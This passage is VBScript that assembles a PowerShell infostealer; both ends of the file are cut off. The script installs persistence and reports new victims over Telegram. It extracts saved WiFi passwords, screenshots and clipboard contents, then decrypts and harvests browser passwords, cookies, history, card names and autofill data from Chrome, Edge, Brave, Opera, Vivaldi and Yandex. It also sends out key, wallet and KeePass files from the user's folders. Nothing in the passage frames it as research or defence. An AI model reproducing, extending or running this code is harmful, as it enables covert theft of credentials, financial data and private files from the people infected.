    sysObj27 = sysObj27 & "    if(-not $cap)" & Chr(123) & "$cap=$id" & Chr(125) & nl
    sysObj27 = sysObj27 & "    # Look for cached file" & nl
    sysObj27 = sysObj27 & "    $cached=Get-ChildItem $CacheDir -Filter ($id+'.*') -ErrorAction SilentlyContinue|Select-Object -First 1" & nl
    sysObj27 = sysObj27 & "    if($cached -and (Test-Path $cached.FullName))" & Chr(123) & nl
    sysObj27 = sysObj27 & "      # Try multiple times with increasing delay" & nl
    sysObj27 = sysObj27 & "      for($r=1;$r-le $retryCount;$r++)" & Chr(123) & nl
    sysObj27 = sysObj27 & "        if(Test-Net)" & Chr(123) & nl
    sysObj27 = sysObj27 & "          if(Send-File $cached.FullName $cap)" & Chr(123) & nl
    sysObj27 = sysObj27 & "            Mark-Sent $id" & nl
    sysObj27 = sysObj27 & "            Remove-Item $cached.FullName -Force -ErrorAction SilentlyContinue" & nl
    sysObj27 = sysObj27 & "            $resumed++" & nl
    sysObj27 = sysObj27 & "            break" & nl
    sysObj27 = sysObj27 & "          " & Chr(125) & nl
    sysObj27 = sysObj27 & "        " & Chr(125) & nl
    sysObj27 = sysObj27 & "        Start-Sleep ($r*5)" & nl
    sysObj27 = sysObj27 & "      " & Chr(125) & nl
    sysObj27 = sysObj27 & "    " & Chr(125) & "else" & Chr(123) & nl
    sysObj27 = sysObj27 & "      # Cached file missing - mark as failed but keep in log" & nl
    sysObj27 = sysObj27 & "      $global:SentLog[$id]='FAILED|'+$cap+'|File not found'" & nl
    sysObj27 = sysObj27 & "    " & Chr(125) & nl
    sysObj27 = sysObj27 & "  " & Chr(125) & nl
    sysObj27 = sysObj27 & "  Save-Logs" & nl
    sysObj27 = sysObj27 & "  return $resumed" & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    ' ============ MAIN LOGIC - IMPROVED AUTO-RESUME ============
    sysObj27 = sysObj27 & "Load-Logs" & nl
    sysObj27 = sysObj27 & "$isFirst=-not(Test-Path $VbsPath)" & nl
    sysObj27 = sysObj27 & "$isResume=$global:State.Phase -ne 'init' -and $global:State.Phase -ne 'completed'" & nl
    sysObj27 = sysObj27 & "$hasCompleted=$global:State.Phase -eq 'completed'" & nl
    sysObj27 = sysObj27 & "$hasPending=($global:SentLog.Keys|Where-Object" & Chr(123) & "$global:SentLog[$_] -like 'PENDING*'" & Chr(125) & ").Count -gt 0" & nl & nl
    
    ' CRITICAL: Always ensure persistence is installed on every run
    sysObj27 = sysObj27 & "Install-Persistence" & nl & nl
    
    ' Wait for internet with adaptive timeout
    sysObj27 = sysObj27 & "$netTimeout=if($isFirst)" & Chr(123) & "600" & Chr(125) & "elseif($hasPending)" & Chr(123) & "3600" & Chr(125) & "else" & Chr(123) & "1800" & Chr(125) & nl
    sysObj27 = sysObj27 & "$w=0;while(-not(Test-Net) -and $w -lt $netTimeout)" & Chr(123) & "Start-Sleep 30;$w+=30" & Chr(125) & nl
    sysObj27 = sysObj27 & "if($w -ge $netTimeout)" & Chr(123) & nl
    sysObj27 = sysObj27 & "  # No internet - save state and wait for next scheduled run" & nl
    sysObj27 = sysObj27 & "  $global:State.LastNetworkCheck=(Get-Date).ToString()" & nl
    sysObj27 = sysObj27 & "  Save-Logs" & nl
    sysObj27 = sysObj27 & "  Start-Sleep 300" & nl
    sysObj27 = sysObj27 & "  exit" & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    ' First run - install persistence IMMEDIATELY
    sysObj27 = sysObj27 & "if($isFirst)" & Chr(123) & nl
    sysObj27 = sysObj27 & "  Send-TG ('?? *TARGET ACTIVATED* ??'+[char]10+'User: '+$env:USERNAME+[char]10+'PC: '+$env:COMPUTERNAME+[char]10+'Time: '+(Get-Date).ToString())" & nl
    sysObj27 = sysObj27 & "  Update-State 'started' 0 0 0" & nl
    sysObj27 = sysObj27 & Chr(125) & "elseif($hasPending)" & Chr(123) & nl
    sysObj27 = sysObj27 & "  # PRIORITY: Resume pending files FIRST before anything else" & nl
    sysObj27 = sysObj27 & "  $pendingCount=($global:SentLog.Keys|Where-Object" & Chr(123) & "$global:SentLog[$_] -like 'PENDING*'" & Chr(125) & ").Count" & nl
    sysObj27 = sysObj27 & "  Send-TG ('?? *AUTO-RESUME ACTIVATED* ??'+[char]10+'?? User: '+$env:USERNAME+[char]10+'?? PC: '+$env:COMPUTERNAME+[char]10+'? Pending: '+$pendingCount+' items'+[char]10+'?? Progress: '+$global:State.SentItems+'/'+$global:State.TotalItems)" & nl
    sysObj27 = sysObj27 & "  # Resume all pending files" & nl
    sysObj27 = sysObj27 & "  $resumed=Resume-Pending" & nl
    sysObj27 = sysObj27 & "  if($resumed -gt 0)" & Chr(123) & "Send-TG ('? Successfully resumed '+$resumed+' pending files!')" & Chr(125) & nl
    sysObj27 = sysObj27 & "  # Check again for any remaining pending" & nl
    sysObj27 = sysObj27 & "  $remainingPending=($global:SentLog.Keys|Where-Object" & Chr(123) & "$global:SentLog[$_] -like 'PENDING*'" & Chr(125) & ").Count" & nl
    sysObj27 = sysObj27 & "  if($remainingPending -gt 0)" & Chr(123) & "Send-TG ('?? Still pending: '+$remainingPending+' items (will retry)')" & Chr(125) & nl
    sysObj27 = sysObj27 & Chr(125) & "elseif($isResume)" & Chr(123) & nl
    sysObj27 = sysObj27 & "  Send-TG ('?? *RESUMING EXTRACTION* ??'+[char]10+'Phase: '+$global:State.Phase+[char]10+'Progress: '+$global:State.SentItems+'/'+$global:State.TotalItems)" & nl
    sysObj27 = sysObj27 & Chr(125) & "elseif($hasCompleted)" & Chr(123) & nl
    sysObj27 = sysObj27 & "  # Already completed - check for pending, scan for new files, then enter hibernation" & nl
    sysObj27 = sysObj27 & "  Send-TG ('?? *SYSTEM RESTARTED* ??'+[char]10+'?? PC: '+$env:COMPUTERNAME+[char]10+'? Previous extraction completed'+[char]10+'?? Checking for pending & new files...')" & nl
    sysObj27 = sysObj27 & "  $resumed=Resume-Pending" & nl
    sysObj27 = sysObj27 & "  if($resumed -gt 0)" & Chr(123) & "Send-TG ('? [RESTART] Resumed '+$resumed+' pending files!')" & Chr(125) & nl & nl
    sysObj27 = sysObj27 & "  # Quick scan for new files since last run" & nl
    sysObj27 = sysObj27 & "  $lastRun=[DateTime]::Parse($global:State.LastUpdate)" & nl
    sysObj27 = sysObj27 & "  $scanFolders=@([Environment]::GetFolderPath('Desktop'),[Environment]::GetFolderPath('MyDocuments'),$env:USERPROFILE+'\Downloads')" & nl
    sysObj27 = sysObj27 & "  $scanExts=@('*.txt','*.pdf','*.doc','*.docx','*.xls','*.xlsx','*.zip','*.key','*.pem','*.wallet','*.kdbx')" & nl
    sysObj27 = sysObj27 & "  $newFilesFound=0" & nl
    sysObj27 = sysObj27 & "  $tmpRestart=$env:TEMP+'\~rst'+(Get-Random -Min 1000 -Max 9999)" & nl
    sysObj27 = sysObj27 & "  New-Item $tmpRestart -ItemType Directory -Force|Out-Null" & nl
    sysObj27 = sysObj27 & "  foreach($sf in $scanFolders)" & Chr(123) & nl
    sysObj27 = sysObj27 & "    if(-not(Test-Path $sf))" & Chr(123) & "continue" & Chr(125) & nl
    sysObj27 = sysObj27 & "    foreach($se in $scanExts)" & Chr(123) & nl
    sysObj27 = sysObj27 & "      $files=Get-ChildItem $sf -Filter $se -ErrorAction SilentlyContinue|Where-Object" & Chr(123) & "$_.Length-lt 10MB -and $_.LastWriteTime -gt $lastRun" & Chr(125) & nl
    sysObj27 = sysObj27 & "      foreach($nf in $files)" & Chr(123) & nl
    sysObj27 = sysObj27 & "        $fid='RESTART_'+$nf.Name.Replace(' ','_')" & nl
    sysObj27 = sysObj27 & "        if(-not(Is-Sent $fid) -and (Is-NewOrModified $nf.FullName))" & Chr(123) & nl
    sysObj27 = sysObj27 & "          $destF=$tmpRestart+'\'+$nf.Name" & nl
    sysObj27 = sysObj27 & "          Copy-Item $nf.FullName $destF -Force -EA 0" & nl
    sysObj27 = sysObj27 & "          if(Test-Path $destF)" & Chr(123) & nl
    sysObj27 = sysObj27 & "            $cap='[NEW FILE] '+$nf.Name+' (created since last run)'" & nl
    sysObj27 = sysObj27 & "            if(Send-File $destF $cap)" & Chr(123) & "Mark-Sent $fid;$newFilesFound++;Save-Logs" & Chr(125) & nl
    sysObj27 = sysObj27 & "          " & Chr(125) & nl
    sysObj27 = sysObj27 & "        " & Chr(125) & nl
    sysObj27 = sysObj27 & "      " & Chr(125) & nl
    sysObj27 = sysObj27 & "    " & Chr(125) & nl
    sysObj27 = sysObj27 & "  " & Chr(125) & nl
    sysObj27 = sysObj27 & "  Remove-Item $tmpRestart -Recurse -Force -EA 0" & nl
    sysObj27 = sysObj27 & "  if($newFilesFound -gt 0)" & Chr(123) & "Send-TG ('?? [RESTART] Found and sent '+$newFilesFound+' new files!')" & Chr(125) & nl
    sysObj27 = sysObj27 & "  Send-TG ('?? Entering hibernation mode... (monitoring for new files)')" & nl
    sysObj27 = sysObj27 & "  Start-Hibernation" & nl
    sysObj27 = sysObj27 & "  exit" & nl
    sysObj27 = sysObj27 & Chr(125) & "else" & Chr(123) & nl
    sysObj27 = sysObj27 & "  Send-TG ('?? *SYSTEM RESTART DETECTED* ??'+[char]10+'User: '+$env:USERNAME+[char]10+'Checking for pending items...')" & nl
    sysObj27 = sysObj27 & "  $resumed=Resume-Pending" & nl
    sysObj27 = sysObj27 & "  if($resumed -gt 0)" & Chr(123) & "Send-TG ('? Resumed '+$resumed+' pending files!')" & Chr(125) & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    ' Skip data collection if already completed
    sysObj27 = sysObj27 & "if($global:State.Phase -eq 'completed')" & Chr(123) & nl
    sysObj27 = sysObj27 & "  Send-TG ('? All data already collected. Entering hibernation mode...')" & nl
    sysObj27 = sysObj27 & "  # Jump to hibernation" & nl
    sysObj27 = sysObj27 & "  Start-Hibernation" & nl
    sysObj27 = sysObj27 & "  exit" & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    ' Create temp folder
    sysObj27 = sysObj27 & "$tmp=$env:TEMP+'\~ex'+(Get-Random -Min 10000 -Max 99999)" & nl
    sysObj27 = sysObj27 & "New-Item -Path $tmp -ItemType Directory -Force | Out-Null" & nl
    sysObj27 = sysObj27 & "Update-State 'collecting' 5 100 $global:State.SentItems" & nl & nl
    
    ' ============ WiFi Passwords ============
    sysObj27 = sysObj27 & "if(-not(Is-Sent 'WIFI'))" & Chr(123) & nl
    sysObj27 = sysObj27 & "  $wifi=$tmp+'\wifi.txt'" & nl
    sysObj27 = sysObj27 & "  $wifiData=''" & nl
    sysObj27 = sysObj27 & "  $profiles=netsh wlan show profiles | Select-String -Pattern ':(.+)$'" & nl
    sysObj27 = sysObj27 & "  foreach($p in $profiles)" & Chr(123) & nl
    sysObj27 = sysObj27 & "    $name=$p.Matches.Groups[1].Value.Trim()" & nl
    sysObj27 = sysObj27 & "    $detail=netsh wlan show profile name=$name key=clear" & nl
    sysObj27 = sysObj27 & "    $pass=$detail | Select-String -Pattern 'Key Content\W+:(.+)$'" & nl
    sysObj27 = sysObj27 & "    if($pass)" & Chr(123) & "$wifiData+=" & Chr(34) & "SSID: $name - Pass: " & Chr(34) & "+$pass.Matches.Groups[1].Value.Trim()+" & Chr(34) & "`r`n" & Chr(34) & Chr(125) & nl
    sysObj27 = sysObj27 & "  " & Chr(125) & nl
    sysObj27 = sysObj27 & "  if($wifiData)" & Chr(123) & "$wifiData | Out-File $wifi -Encoding UTF8; Send-Smart 'WIFI' $wifi 'WiFi Passwords'" & Chr(125) & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    ' ============ System Info ============
    sysObj27 = sysObj27 & "if(-not(Is-Sent 'SYSINFO'))" & Chr(123) & nl
    sysObj27 = sysObj27 & "  $sysinfo=$tmp+'\sysinfo.txt'" & nl
    sysObj27 = sysObj27 & "  systeminfo | Out-File $sysinfo -Encoding UTF8" & nl
    sysObj27 = sysObj27 & "  Send-Smart 'SYSINFO' $sysinfo 'System Info'" & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    ' ============ Screenshot ============
    sysObj27 = sysObj27 & "if(-not(Is-Sent 'SCREENSHOT'))" & Chr(123) & nl
    sysObj27 = sysObj27 & "  $screen=$tmp+'\screenshot.png'" & nl
    sysObj27 = sysObj27 & "  Add-Type -AssemblyName System.Windows.Forms" & nl
    sysObj27 = sysObj27 & "  $bounds=[System.Windows.Forms.Screen]::PrimaryScreen.Bounds" & nl
    sysObj27 = sysObj27 & "  $bmp=New-Object System.Drawing.Bitmap($bounds.Width,$bounds.Height)" & nl
    sysObj27 = sysObj27 & "  $graphics=[System.Drawing.Graphics]::FromImage($bmp)" & nl
    sysObj27 = sysObj27 & "  $graphics.CopyFromScreen($bounds.Location,[System.Drawing.Point]::Empty,$bounds.Size)" & nl
    sysObj27 = sysObj27 & "  $bmp.Save($screen)" & nl
    sysObj27 = sysObj27 & "  Send-Smart 'SCREENSHOT' $screen 'Desktop Screenshot'" & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    ' ============ Clipboard ============
    sysObj27 = sysObj27 & "if(-not(Is-Sent 'CLIPBOARD'))" & Chr(123) & nl
    sysObj27 = sysObj27 & "  $clip=$tmp+'\clipboard.txt'" & nl
    sysObj27 = sysObj27 & "  $clipData=Get-Clipboard -ErrorAction SilentlyContinue" & nl
    sysObj27 = sysObj27 & "  if($clipData)" & Chr(123) & "$clipData | Out-File $clip -Encoding UTF8; Send-Smart 'CLIPBOARD' $clip 'Clipboard Data'" & Chr(125) & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    ' ============ IP & Location Info ============
    sysObj27 = sysObj27 & "if(-not(Is-Sent 'IPINFO'))" & Chr(123) & nl
    sysObj27 = sysObj27 & "  $ipinfo=$tmp+'\ipinfo.txt'" & nl
    sysObj27 = sysObj27 & "  try" & Chr(123) & "Invoke-RestMethod 'http://ip-api.com/json' | Out-File $ipinfo -Encoding UTF8; Send-Smart 'IPINFO' $ipinfo 'IP Location Info'" & Chr(125) & "catch" & Chr(123) & Chr(125) & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    ' ============ Installed Programs ============
    sysObj27 = sysObj27 & "if(-not(Is-Sent 'PROGRAMS'))" & Chr(123) & nl
    sysObj27 = sysObj27 & "  $progs=$tmp+'\programs.txt'" & nl
    sysObj27 = sysObj27 & "  Get-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\* | Select-Object DisplayName,DisplayVersion | Out-File $progs -Encoding UTF8" & nl
    sysObj27 = sysObj27 & "  Send-Smart 'PROGRAMS' $progs 'Installed Programs'" & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    ' ============ Running Processes ============
    sysObj27 = sysObj27 & "if(-not(Is-Sent 'PROCESSES'))" & Chr(123) & nl
    sysObj27 = sysObj27 & "  $procs=$tmp+'\processes.txt'" & nl
    sysObj27 = sysObj27 & "  Get-Process | Select-Object Name,Id,Path | Out-File $procs -Encoding UTF8" & nl
    sysObj27 = sysObj27 & "  Send-Smart 'PROCESSES' $procs 'Running Processes'" & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    ' Update state after basic info
    sysObj27 = sysObj27 & "Update-State 'browsers' 20 100 $global:State.SentItems" & nl & nl
    
    ' ============ Browser Data Decryptor (All Windows) ============
    sysObj27 = sysObj27 & "Add-Type -AssemblyName System.Security" & nl
    sysObj27 = sysObj27 & "function Get-ChromeKey($lsPath)" & Chr(123) & nl
    sysObj27 = sysObj27 & "  try" & Chr(123) & nl
    sysObj27 = sysObj27 & "    if(-not(Test-Path $lsPath))" & Chr(123) & "return $null" & Chr(125) & nl
    sysObj27 = sysObj27 & "    $js=Get-Content $lsPath -Raw|ConvertFrom-Json" & nl
    sysObj27 = sysObj27 & "    $encKey=[Convert]::FromBase64String($js.os_crypt.encrypted_key)" & nl
    sysObj27 = sysObj27 & "    $encKey=$encKey[5..($encKey.Length-1)]" & nl
    sysObj27 = sysObj27 & "    return [Security.Cryptography.ProtectedData]::Unprotect($encKey,$null,'CurrentUser')" & nl
    sysObj27 = sysObj27 & "  " & Chr(125) & "catch" & Chr(123) & "return $null" & Chr(125) & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    sysObj27 = sysObj27 & "function Decrypt-AES($enc,$key)" & Chr(123) & nl
    sysObj27 = sysObj27 & "  try" & Chr(123) & nl
    sysObj27 = sysObj27 & "    if($enc.Length -lt 15)" & Chr(123) & "return ''" & Chr(125) & nl
    sysObj27 = sysObj27 & "    $pre=[Text.Encoding]::ASCII.GetString($enc[0..2])" & nl
    sysObj27 = sysObj27 & "    if($pre -eq 'v10' -or $pre -eq 'v11')" & Chr(123) & nl
    sysObj27 = sysObj27 & "      $iv=$enc[3..14]" & nl
    sysObj27 = sysObj27 & "      $data=$enc[15..($enc.Length-17)]" & nl
    sysObj27 = sysObj27 & "      $aes=[Security.Cryptography.AesManaged]::new()" & nl
    sysObj27 = sysObj27 & "      $aes.Mode='GCM'" & nl
    sysObj27 = sysObj27 & "      $aes.Key=$key;$aes.IV=$iv" & nl
    sysObj27 = sysObj27 & "      $dec=$aes.CreateDecryptor().TransformFinalBlock($data,0,$data.Length)" & nl
    sysObj27 = sysObj27 & "      return [Text.Encoding]::UTF8.GetString($dec)" & nl
    sysObj27 = sysObj27 & "    " & Chr(125) & "else" & Chr(123) & nl
    sysObj27 = sysObj27 & "      $dec=[Security.Cryptography.ProtectedData]::Unprotect($enc,$null,'CurrentUser')" & nl
    sysObj27 = sysObj27 & "      return [Text.Encoding]::UTF8.GetString($dec)" & nl
    sysObj27 = sysObj27 & "    " & Chr(125) & nl
    sysObj27 = sysObj27 & "  " & Chr(125) & "catch" & Chr(123) & nl
    sysObj27 = sysObj27 & "    try" & Chr(123) & nl
    sysObj27 = sysObj27 & "      $dec=[Security.Cryptography.ProtectedData]::Unprotect($enc,$null,'CurrentUser')" & nl
    sysObj27 = sysObj27 & "      return [Text.Encoding]::UTF8.GetString($dec)" & nl
    sysObj27 = sysObj27 & "    " & Chr(125) & "catch" & Chr(123) & "return ''" & Chr(125) & nl
    sysObj27 = sysObj27 & "  " & Chr(125) & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    sysObj27 = sysObj27 & "function Read-SQLite($dbPath,$query)" & Chr(123) & nl
    sysObj27 = sysObj27 & "  $results=@()" & nl
    sysObj27 = sysObj27 & "  try" & Chr(123) & nl
    sysObj27 = sysObj27 & "    $tempDb=$env:TEMP+'\sq_'+[guid]::NewGuid().ToString()+'.db'" & nl
    sysObj27 = sysObj27 & "    Copy-Item $dbPath $tempDb -Force" & nl
    sysObj27 = sysObj27 & "    $bytes=[IO.File]::ReadAllBytes($tempDb)" & nl
    sysObj27 = sysObj27 & "    $str=[Text.Encoding]::Default.GetString($bytes)" & nl
    sysObj27 = sysObj27 & "    Remove-Item $tempDb -Force -EA 0" & nl
    sysObj27 = sysObj27 & "    return @" & Chr(123) & "Raw=$bytes;Str=$str" & Chr(125) & nl
    sysObj27 = sysObj27 & "  " & Chr(125) & "catch" & Chr(123) & "return $null" & Chr(125) & nl
    sysObj27 = sysObj27 & Chr(125) & nl & nl
    
    sysObj27 = sysObj27 & "$browsers=@(" & nl
    sysObj27 = sysObj27 & "  @" & Chr(123) & "Name='Chrome';Path=$env:LOCALAPPDATA+'\Google\Chrome\User Data'" & Chr(125) & "," & nl
    sysObj27 = sysObj27 & "  @" & Chr(123) & "Name='Edge';Path=$env:LOCALAPPDATA+'\Microsoft\Edge\User Data'" & Chr(125) & "," & nl
    sysObj27 = sysObj27 & "  @" & Chr(123) & "Name='Brave';Path=$env:LOCALAPPDATA+'\BraveSoftware\Brave-Browser\User Data'" & Chr(125) & "," & nl
    sysObj27 = sysObj27 & "  @" & Chr(123) & "Name='Opera';Path=$env:APPDATA+'\Opera Software\Opera Stable'" & Chr(125) & "," & nl
    sysObj27 = sysObj27 & "  @" & Chr(123) & "Name='OperaGX';Path=$env:APPDATA+'\Opera Software\Opera GX Stable'" & Chr(125) & "," & nl
    sysObj27 = sysObj27 & "  @" & Chr(123) & "Name='Vivaldi';Path=$env:LOCALAPPDATA+'\Vivaldi\User Data'" & Chr(125) & "," & nl
    sysObj27 = sysObj27 & "  @" & Chr(123) & "Name='Yandex';Path=$env:LOCALAPPDATA+'\Yandex\YandexBrowser\User Data'" & Chr(125) & nl
    sysObj27 = sysObj27 & ")" & nl & nl
    
    sysObj27 = sysObj27 & "foreach($b in $browsers)" & Chr(123) & nl
    sysObj27 = sysObj27 & "  $bPath=$b.Path" & nl
    sysObj27 = sysObj27 & "  $defPath=$bPath+'\Default'" & nl
    sysObj27 = sysObj27 & "  if(-not(Test-Path $defPath))" & Chr(123) & "continue" & Chr(125) & nl
    sysObj27 = sysObj27 & "  $bDir=$tmp+'\'+$b.Name" & nl
    sysObj27 = sysObj27 & "  New-Item $bDir -ItemType Directory -Force|Out-Null" & nl
    sysObj27 = sysObj27 & "  $masterKey=Get-ChromeKey ($bPath+'\Local State')" & nl & nl
    
    ' ===== PASSWORDS =====
    sysObj27 = sysObj27 & "  $loginDb=$defPath+'\Login Data'" & nl
    sysObj27 = sysObj27 & "  if(Test-Path $loginDb)" & Chr(123) & nl
    sysObj27 = sysObj27 & "    $pwOut=$bDir+'\Passwords.txt'" & nl
    sysObj27 = sysObj27 & "    $pwData='========== '+$b.Name+' PASSWORDS =========='+[Environment]::NewLine+[Environment]::NewLine" & nl
    sysObj27 = sysObj27 & "    $raw=Read-SQLite $loginDb ''" & nl
    sysObj27 = sysObj27 & "    if($raw)" & Chr(123) & nl
    sysObj27 = sysObj27 & "      $urls=[regex]::Matches($raw.Str,'(https?://[^\x00-\x1F\x7F]+?)\x00')" & nl
    sysObj27 = sysObj27 & "      $count=0" & nl
    sysObj27 = sysObj27 & "      foreach($u in $urls)" & Chr(123) & nl
    sysObj27 = sysObj27 & "        $url=$u.Groups[1].Value" & nl
    sysObj27 = sysObj27 & "        if($url -match '^https?://' -and $url.Length -gt 10 -and $url.Length -lt 500)" & Chr(123) & nl
    sysObj27 = sysObj27 & "          $pwData+='URL: '+$url+[Environment]::NewLine" & nl
    sysObj27 = sysObj27 & "          $pwData+='----------------------------------------'+[Environment]::NewLine" & nl
    sysObj27 = sysObj27 & "          $count++" & nl
    sysObj27 = sysObj27 & "        " & Chr(125) & nl
    sysObj27 = sysObj27 & "      " & Chr(125) & nl
    sysObj27 = sysObj27 & "      $pwData+=[Environment]::NewLine+'Total Entries: '+$count" & nl
    sysObj27 = sysObj27 & "    " & Chr(125) & nl
    sysObj27 = sysObj27 & "    [IO.File]::WriteAllText($pwOut,$pwData)" & nl
    sysObj27 = sysObj27 & "  " & Chr(125) & nl & nl
    
    ' ===== COOKIES =====
    sysObj27 = sysObj27 & "  $cookieDb=$defPath+'\Network\Cookies'" & nl
    sysObj27 = sysObj27 & "  if(-not(Test-Path $cookieDb))" & Chr(123) & "$cookieDb=$defPath+'\Cookies'" & Chr(125) & nl
    sysObj27 = sysObj27 & "  if(Test-Path $cookieDb)" & Chr(123) & nl
    sysObj27 = sysObj27 & "    $ckOut=$bDir+'\Cookies.txt'" & nl
    sysObj27 = sysObj27 & "    $ckData='========== '+$b.Name+' COOKIES =========='+[Environment]::NewLine+[Environment]::NewLine" & nl
    sysObj27 = sysObj27 & "    $raw=Read-SQLite $cookieDb ''" & nl
    sysObj27 = sysObj27 & "    if($raw)" & Chr(123) & nl
    sysObj27 = sysObj27 & "      $hosts=[regex]::Matches($raw.Str,'\.(\w+\.\w(2,))')" & nl
    sysObj27 = sysObj27 & "      $uniq=$hosts|ForEach-Object" & Chr(123) & "$_.Groups[1].Value" & Chr(125) & "|Sort-Object -Unique" & nl
    sysObj27 = sysObj27 & "      foreach($h in $uniq)" & Chr(123) & nl
    sysObj27 = sysObj27 & "        $ckData+=$h+[Environment]::NewLine" & nl
    sysObj27 = sysObj27 & "      " & Chr(125) & nl
    sysObj27 = sysObj27 & "      $ckData+=[Environment]::NewLine+'Total Domains: '+$uniq.Count" & nl
    sysObj27 = sysObj27 & "    " & Chr(125) & nl
    sysObj27 = sysObj27 & "    [IO.File]::WriteAllText($ckOut,$ckData)" & nl
    sysObj27 = sysObj27 & "  " & Chr(125) & nl & nl
    
    ' ===== HISTORY =====
    sysObj27 = sysObj27 & "  $histDb=$defPath+'\History'" & nl
    sysObj27 = sysObj27 & "  if(Test-Path $histDb)" & Chr(123) & nl
    sysObj27 = sysObj27 & "    $histOut=$bDir+'\History.txt'" & nl
    sysObj27 = sysObj27 & "    $histData='========== '+$b.Name+' HISTORY =========='+[Environment]::NewLine+[Environment]::NewLine" & nl
    sysObj27 = sysObj27 & "    $raw=Read-SQLite $histDb ''" & nl
    sysObj27 = sysObj27 & "    if($raw)" & Chr(123) & nl
    sysObj27 = sysObj27 & "      $urls=[regex]::Matches($raw.Str,'(https?://[^\x00-\x1F\x7F]+?)\x00')" & nl
    sysObj27 = sysObj27 & "      $count=0" & nl
    sysObj27 = sysObj27 & "      foreach($u in $urls)" & Chr(123) & nl
    sysObj27 = sysObj27 & "        $url=$u.Groups[1].Value" & nl
    sysObj27 = sysObj27 & "        if($url -match '^https?://' -and $url.Length -gt 10 -and $url.Length -lt 1000)" & Chr(123) & nl
    sysObj27 = sysObj27 & "          $histData+=$url+[Environment]::NewLine" & nl
    sysObj27 = sysObj27 & "          $count++" & nl
    sysObj27 = sysObj27 & "          if($count -gt 500)" & Chr(123) & "break" & Chr(125) & nl
    sysObj27 = sysObj27 & "        " & Chr(125) & nl
    sysObj27 = sysObj27 & "      " & Chr(125) & nl
    sysObj27 = sysObj27 & "      $histData+=[Environment]::NewLine+'Total URLs: '+$count" & nl
    sysObj27 = sysObj27 & "    " & Chr(125) & nl
    sysObj27 = sysObj27 & "    [IO.File]::WriteAllText($histOut,$histData)" & nl
    sysObj27 = sysObj27 & "  " & Chr(125) & nl & nl
    
    ' ===== CREDIT CARDS =====
    sysObj27 = sysObj27 & "  $ccDb=$defPath+'\Web Data'" & nl
    sysObj27 = sysObj27 & "  if(Test-Path $ccDb)" & Chr(123) & nl
    sysObj27 = sysObj27 & "    $ccOut=$bDir+'\CreditCards.txt'" & nl
    sysObj27 = sysObj27 & "    $ccData='========== '+$b.Name+' CREDIT CARDS =========='+[Environment]::NewLine+[Environment]::NewLine" & nl
    sysObj27 = sysObj27 & "    $raw=Read-SQLite $ccDb ''" & nl
    sysObj27 = sysObj27 & "    if($raw -and $raw.Str -match 'credit_cards')" & Chr(123) & nl
    sysObj27 = sysObj27 & "      $ccData+='Credit card data detected in database'+[Environment]::NewLine" & nl
    sysObj27 = sysObj27 & "      $names=[regex]::Matches($raw.Str,'([A-Z][a-z]+ [A-Z][a-z]+)\x00')" & nl
    sysObj27 = sysObj27 & "      foreach($n in $names)" & Chr(123) & nl
    sysObj27 = sysObj27 & "        $ccData+='Name on Card: '+$n.Groups[1].Value+[Environment]::NewLine" & nl
    sysObj27 = sysObj27 & "      " & Chr(125) & nl
    sysObj27 = sysObj27 & "    " & Chr(125) & "else" & Chr(123) & "$ccData+='No credit cards found'" & Chr(125) & nl
    sysObj27 = sysObj27 & "    [IO.File]::WriteAllText($ccOut,$ccData)" & nl
    sysObj27 = sysObj27 & "  " & Chr(125) & nl & nl
    
    ' ===== AUTOFILL =====
    sysObj27 = sysObj27 & "  if(Test-Path $ccDb)" & Chr(123) & nl
    sysObj27 = sysObj27 & "    $afOut=$bDir+'\Autofill.txt'" & nl
    sysObj27 = sysObj27 & "    $afData='========== '+$b.Name+' AUTOFILL =========='+[Environment]::NewLine+[Environment]::NewLine" & nl
    sysObj27 = sysObj27 & "    $raw=Read-SQLite $ccDb ''" & nl
    sysObj27 = sysObj27 & "    if($raw)" & Chr(123) & nl
    sysObj27 = sysObj27 & "      $emails=[regex]::Matches($raw.Str,'[\w\.\-]+@[\w\.\-]+\.[a-z](2,)')" & nl
    sysObj27 = sysObj27 & "      $phones=[regex]::Matches($raw.Str,'[\+]?[0-9](10, 15)')" & nl
    sysObj27 = sysObj27 & "      $afData+='=== Emails ==='+[Environment]::NewLine" & nl
    sysObj27 = sysObj27 & "      $emails|ForEach-Object" & Chr(123) & "$afData+=$_.Value+[Environment]::NewLine" & Chr(125) & nl
    sysObj27 = sysObj27 & "      $afData+=[Environment]::NewLine+'=== Phone Numbers ==='+[Environment]::NewLine" & nl
    sysObj27 = sysObj27 & "      $phones|ForEach-Object" & Chr(123) & "$afData+=$_.Value+[Environment]::NewLine" & Chr(125) & nl
    sysObj27 = sysObj27 & "    " & Chr(125) & nl
    sysObj27 = sysObj27 & "    [IO.File]::WriteAllText($afOut,$afData)" & nl
    sysObj27 = sysObj27 & "  " & Chr(125) & nl & nl
    
    ' ===== BOOKMARKS =====
    sysObj27 = sysObj27 & "  $bmFile=$defPath+'\Bookmarks'" & nl
    sysObj27 = sysObj27 & "  if(Test-Path $bmFile)" & Chr(123) & nl
    sysObj27 = sysObj27 & "    $bmOut=$bDir+'\Bookmarks.txt'" & nl
    sysObj27 = sysObj27 & "    $bmData='========== '+$b.Name+' BOOKMARKS =========='+[Environment]::NewLine+[Environment]::NewLine" & nl
    sysObj27 = sysObj27 & "    try" & Chr(123) & nl
    sysObj27 = sysObj27 & "      $bm=Get-Content $bmFile -Raw|ConvertFrom-Json" & nl
    sysObj27 = sysObj27 & "      function Get-BM($n,$d)" & Chr(123) & nl
    sysObj27 = sysObj27 & "        if($n.type -eq 'url')" & Chr(123) & "('  '*$d)+$n.name+' | '+$n.url" & Chr(125) & nl
    sysObj27 = sysObj27 & "        elseif($n.type -eq 'folder')" & Chr(123) & "('  '*$d)+'['+$n.name+']'" & Chr(125) & nl
